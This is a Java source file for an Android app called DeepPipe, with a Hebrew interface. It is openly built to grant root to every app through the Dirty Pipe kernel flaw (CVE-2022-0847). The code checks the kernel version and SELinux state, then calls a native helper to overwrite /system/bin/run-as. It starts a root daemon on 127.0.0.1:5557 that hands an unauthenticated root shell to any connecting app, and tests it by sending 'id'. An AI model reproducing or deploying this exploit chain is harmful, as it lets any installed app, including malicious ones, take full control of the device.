package org.nobootloader.deeppipe;

import android.app.Activity;
import android.app.AlertDialog;
import android.graphics.Typeface;
import android.os.Bundle;
import android.text.TextUtils;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import java.io.BufferedReader;
import java.io.File;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * DeepPipe — one button: give su to every app on devices that ship with
 * SELinux disabled/permissive and an unpatched Dirty Pipe kernel (5.8–5.16).
 *
 * Chain: Dirty Pipe → overwrite /system/bin/run-as with a tiny stub →
 * exec run-as (euid 0 because SELinux is off) → stub execs our root daemon
 * (staged in this app's filesDir) → daemon listens on 127.0.0.1:5557 →
 * every app that connects gets a root shell → run-as is restored.
 */
public class MainActivity extends Activity {

    private static final int PORT = 5557;
    private static final String RUN_AS = "/system/bin/run-as";

    private TextView statusView;
    private TextView logView;
    private Button installButton;
    private Button testButton;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setLayoutDirection(View.LAYOUT_DIRECTION_RTL);
        root.setPadding(dp(16), dp(16), dp(16), dp(16));

        TextView title = new TextView(this);
        title.setText("DeepPipe — su לכל אפליקציה");
        title.setTextSize(22);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        title.setGravity(Gravity.RIGHT);
        root.addView(title);

        TextView warning = new TextView(this);
        warning.setText("CVE-2022-0847 (Dirty Pipe) · קוד OPENSOURCE · GPL-2.0\n"
                + "עובד ONLY על: קרנל 5.8–5.16 לא מתוקן + SELinux כבוי/permissive (head units, TV boxes, דגמים סיניים זולים).\n"
                + "על SELinux enforcing — לא יעבוד (domain runas חסום ל-setenforce).\n"
                + "זמני: reboot מנקה הכול. שימוש במכשירים בבעלותך בלבד.\n"
                + "האזהרה: ברגע שהשירות פועל, כל אפליקציה שמתחברת ל-127.0.0.1:5557 מקבלת root shell.");
        warning.setTextSize(13);
        warning.setPadding(0, dp(8), 0, dp(8));
        root.addView(warning);

        statusView = new TextView(this);
        statusView.setText("לוחץ 'בדיקת התאמה' כדי לראות אם המכשיר רלוונטי.");
        statusView.setTextSize(14);
        statusView.setPadding(0, dp(8), 0, dp(8));
        root.addView(statusView);

        LinearLayout row1 = new LinearLayout(this);
        row1.setOrientation(LinearLayout.HORIZONTAL);
        row1.setPadding(0, dp(4), 0, dp(4));
        Button checkButton = new Button(this);
        checkButton.setText("בדיקת התאמה");
        checkButton.setLayoutParams(new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        checkButton.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { runCheck(); }
        });
        row1.addView(checkButton);
        installButton = new Button(this);
        installButton.setText("הקנה SU לכל האפליקציות");
        installButton.setLayoutParams(new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1.2f));
        installButton.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { confirmInstall(); }
        });
        row1.addView(installButton);
        root.addView(row1);

        testButton = new Button(this);
        testButton.setText("בדיקת חיבור (id)");
        testButton.setOnClickListener(new View.OnClickListener() {
            @Override public void onClick(View v) { runTest(); }
        });
        root.addView(testButton);

        logView = new TextView(this);
        logView.setTextSize(12);
        logView.setTypeface(Typeface.MONOSPACE);
        logView.setTextIsSelectable(true);
        logView.setPadding(dp(8), dp(8), dp(8), dp(8));
        logView.setText("");

        ScrollView scroll = new ScrollView(this);
        scroll.addView(logView);
        root.addView(scroll, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 0, 1f));

        setContentView(root);
    }

    private int dp(int v) {
        return (int) (v * getResources().getDisplayMetrics().density + 0.5f);
    }

    /* ---------------- kernel / selinux checks ---------------- */

    private static class Kernel {
        int major, minor, patch;
        String raw;
    }

    private Kernel parseKernel() {
        String osv = System.getProperty("os.version");
        if (osv == null) return null;
        Matcher m = Pattern.compile("^(\\d+)\\.(\\d+)(?:\\.(\\d+))?").matcher(osv.trim());
        if (!m.find()) return null;
        Kernel k = new Kernel();
        k.raw = osv.trim();
        k.major = Integer.parseInt(m.group(1));
        k.minor = Integer.parseInt(m.group(2));
        k.patch = m.group(3) != null ? Integer.parseInt(m.group(3)) : 0;
        return k;
    }

    /** Returns null if the kernel is in the vulnerable range, otherwise a reason. */
    private String kernelNotVulnerableReason(Kernel k) {
        if (k == null) return "לא ניתן לקרוא את גרסת הקרנל (os.version)";
        if (k.major < 5 || (k.major == 5 && k.minor < 8))
            return "קרנל " + k.raw + " — מתחת ל-5.8; Dirty Pipe לא קיים בענף";
        if (k.major > 5 || (k.major == 5 && k.minor >= 17))
            return "קרנל " + k.raw + " — אחרי התיקון upstream (5.17)";
        boolean fixed = (k.minor == 16 && k.patch >= 11)
                || (k.minor == 15 && k.patch >= 25)
                || (k.minor == 10 && k.patch >= 102);
        if (fixed) return "קרנל " + k.raw + " — גרסה מתוקנת (5.16.11 / 5.15.25 / 5.10.102)";
        return null;
    }

    /** "enforcing" / "permissive" / "disabled" / "unknown" */
    private String selinuxState() {
        try {
            File f = new File("/sys/fs/selinux/enforce");
            if (f.exists()) {
                String s = readAll(new java.io.FileInputStream(f)).trim();
                if ("1".equals(s)) return "enforcing";
                if ("0".equals(s)) return "permissive";
            }
        } catch (Throwable ignored) {
        }
        try {
            Process p = new ProcessBuilder("/system/bin/getenforce")
                    .redirectErrorStream(true).start();
            String out = readAll(p.getInputStream()).trim().toLowerCase();
            p.waitFor();
            if (out.contains("enforcing")) return "enforcing";
            if (out.contains("permissive")) return "permissive";
            if (out.contains("disabled")) return "disabled";
        } catch (Throwable ignored) {
        }
        return "unknown";
    }

    private static String readAll(java.io.InputStream in) throws java.io.IOException {
        StringBuilder sb = new StringBuilder();
        try (BufferedReader r = new BufferedReader(new InputStreamReader(in))) {
            String line;
            while ((line = r.readLine()) != null) sb.append(line).append('\n');
        }
        return sb.toString();
    }

    private String readinessReport(String slState, Kernel k, String kernelBad) {
        StringBuilder sb = new StringBuilder();
        sb.append("קרנל: ").append(k != null ? k.raw : "?").append("\n");
        sb.append("SELinux: ").append(slState.toUpperCase()).append("\n");
        if (kernelBad != null) {
            sb.append("סטטוס: לא רלוונטי — ").append(kernelBad);
            return sb.toString();
        }
        if ("enforcing".equals(slState)) {
            sb.append("סטטוס: לא יעבוד — SELinux enforcing. domain runas חסום ל-setenforce; "
                    + "נדרש מכשיר שמגיע עם SELinux כבוי/permissive.");
            return sb.toString();
        }
        sb.append("סטטוס: מוכן — קרנל בטווח הפגיע + SELinux ")
                .append("unknown".equals(slState) ? "לא ידוע (ננסה)" : slState);
        return sb.toString();
    }

    private void runCheck() {
        final String sl = selinuxState();
        final Kernel k = parseKernel();
        final String bad = kernelNotVulnerableReason(k);
        statusView.setText(readinessReport(sl, k, bad));
    }

    /* ---------------- stage (one button) ---------------- */

    private void confirmInstall() {
        new AlertDialog.Builder(this)
                .setTitle("להקנות SU לכל האפליקציות?")
                .setMessage("הפעולה תזריק stub ל-" + RUN_AS + " (דרך Dirty Pipe), תריץ אותו כ-euid 0, "
                        + "תעלה daemon root על 127.0.0.1:" + PORT + " ותשחזר את run-as.\n\n"
                        + "מגבלות: רק קרנל 5.8–5.16 לא מתוקן + SELinux Disabled/Permissive. "
                        + "זמני — reboot מנקה.\n\n"
                        + "המשך?")
                .setPositiveButton("הפעל", (dialog, which) -> runInstall())
                .setNegativeButton("ביטול", null)
                .show();
    }

    private void runInstall() {
        final String sl = selinuxState();
        final Kernel k = parseKernel();
        final String bad = kernelNotVulnerableReason(k);
        statusView.setText(readinessReport(sl, k, bad));
        if (bad != null || "enforcing".equals(sl)) {
            appendLog("\n[!] תנאי התאמה לא מתקיימים — לא מריץ.\n");
            return;
        }

        installButton.setEnabled(false);
        appendLog("\n$ מתחיל...\n");
        new Thread(() -> {
            String out;
            try {
                File lib = new File(getApplicationInfo().nativeLibraryDir, "librunas.so");
                File server = new File(getFilesDir(), "ssrv");
                if (!lib.isFile()) {
                    out = "חסר " + lib + " (jniLib לא חולץ — extractNativeLibs?)";
                } else {
                    ProcessBuilder pb = new ProcessBuilder(
                            lib.getAbsolutePath(), "stage", RUN_AS,
                            server.getAbsolutePath(), String.valueOf(PORT));
                    pb.redirectErrorStream(true);
                    Process p = pb.start();
                    StringBuilder sb = new StringBuilder();
                    try (BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
                        String line;
                        while ((line = r.readLine()) != null) sb.append(line).append('\n');
                    }
                    int rc = p.waitFor();
                    out = sb + "[exit=" + rc + "]";
                }
            } catch (Throwable t) {
                out = "שגיאה: " + t;
            }
            final String result = out;
            runOnUiThread(() -> {
                appendLog(result);
                installButton.setEnabled(true);
                try {
                    Thread.sleep(400);
                } catch (InterruptedException ignored) {}
                runTest();
            });
        }).start();
    }

    /* ---------------- test connection ---------------- */

    private void runTest() {
        appendLog("\n$ בודק 127.0.0.1:" + PORT + " ...\n");
        new Thread(() -> {
            String out;
            try (Socket s = new Socket()) {
                s.connect(new InetSocketAddress("127.0.0.1", PORT), 2000);
                s.setSoTimeout(1500);
                OutputStream os = s.getOutputStream();
                os.write("id\ngetenforce\n".getBytes("UTF-8"));
                os.flush();
                StringBuilder sb = new StringBuilder();
                BufferedReader r = new BufferedReader(
                        new InputStreamReader(s.getInputStream(), "UTF-8"));
                try {
                    long end = System.currentTimeMillis() + 1200;
                    while (System.currentTimeMillis() < end) {
                        if (r.ready()) {
                            int c = r.read();
                            if (c < 0) break;
                            sb.append((char) c);
                        } else {
                            try { Thread.sleep(30); } catch (InterruptedException ignored) { break; }
                        }
                    }
                } catch (Throwable ignored) {}
                out = sb.length() > 0 ? sb.toString() : "(חיבור הצליח, אין פלט)";
            } catch (Throwable t) {
                out = "החיבור נכשל: " + t.getMessage();
            }
            final String result = out;
            runOnUiThread(() -> appendLog(result + "\n"));
        }).start();
    }

    private void appendLog(String s) {
        logView.append(s);
    }
}
